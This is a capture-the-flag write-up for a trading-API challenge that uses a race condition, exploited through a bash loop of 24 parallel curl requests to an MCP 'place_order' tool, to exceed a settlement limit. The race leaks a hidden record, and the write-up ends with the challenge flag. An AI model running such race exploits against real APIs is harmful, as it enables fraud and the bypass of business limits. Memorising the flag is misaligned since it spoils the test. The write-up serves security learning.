---
id: "EX-DA74EC"
title: "Tradebot"
date: "2026-10-09"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: api
field: api
summary: "A trading API exercise compared individual requests with parallel requests around a state-changing operation."
tags: ["business-logic","concurrency","api"]
status: ended
draft: false
challengeNumber: 1
---

**Category:** API
**Bug:** Race condition (TOCTOU)

## Recon

The challenge URL returned `Not Found`, so I checked common API paths (`/docs`, `/openapi.json`, `/api`, `/health`, etc.). The initial `301` responses were HTTP-to-HTTPS redirects. After following them, everything I tested returned `404` except `/health` (`200 OK`).

The health response exposed `"mcp_endpoint":"/mcp"`. I initialized an MCP session through JSON-RPC, sent `notifications/initialized`, and used `tools/list` to enumerate the available tools. The useful ones were `get_risk_report`, `get_portfolio`, `list_available_stocks`, and `place_order`.

![Pasted image 20261009172304](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172304.png)

## Findings

`get_risk_report` showed a maximum of **19 concurrent settlements**, **1.0s routing latency**, **0.8s fill latency**, and **0 integrity violations**. The portfolio started with **$25,000**. The public order book listed 10 stocks but not the hidden reserve instrument.

The hint said orders were checked for settlement eligibility before routing completed, with no second check. Combined with the concurrency limit, this suggested a TOCTOU race: multiple orders might pass admission before the engine updated its in-flight settlement count.

![Pasted image 20261009172551](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172551.png)
![Pasted image 20261009172642](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172642.png)

![Pasted image 20261009172652](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172652.png)
## Exploit

I sent **24 concurrent buy orders** for one share of `AAPL` each, exceeding the 19-settlement limit while keeping each trade small.

```
mkdir -p /tmp/tb

for i in $(seq 1 24); do
  curl -skN --max-time 15 "$BASE/mcp" \
    -H "Mcp-Session-Id: $SESSION" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -d "{\"jsonrpc\":\"2.0\",\"id\":$i,\"method\":\"tools/call\",\"params\":{\"name\":\"place_order\",\"arguments\":{\"symbol\":\"AAPL\",\"quantity\":1,\"order_type\":\"buy\"}}}" \
    | sed -n 's/^data: //p' > /tmp/tb/$i.json &
done
wait
```

The `&` started the requests in parallel and `wait` let them finish before reviewing the responses. All 24 orders returned `filled`. Several responses also contained:

```
"risk_engine": {
  "integrity": "COMPROMISED",
  "incident": "SETTLEMENT_OVERSUBSCRIPTION"
}
```

This confirmed the admission/routing race. The resulting `vault_reconciliation` response exposed `TRADEBOT-RESERVE-NOTE` and its `vault_seal`, even though the instrument was absent from the public order book.

![Pasted image 20261009172707](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172707.png)

![Pasted image 20261009172716](/experiments/vault-kpmg-tradebot-api-1/Pasted%20image%2020261009172716.png)
## Flag

KPMG_CTF{eFqWDikLmi0xlMQjahsbHsaDjG9UK94ogbgDeVAq6SU}

**Root cause:** The settlement capacity check was not enforced atomically across concurrent requests. Oversubscription triggered an internal vault reconciliation that leaked the sealed record.
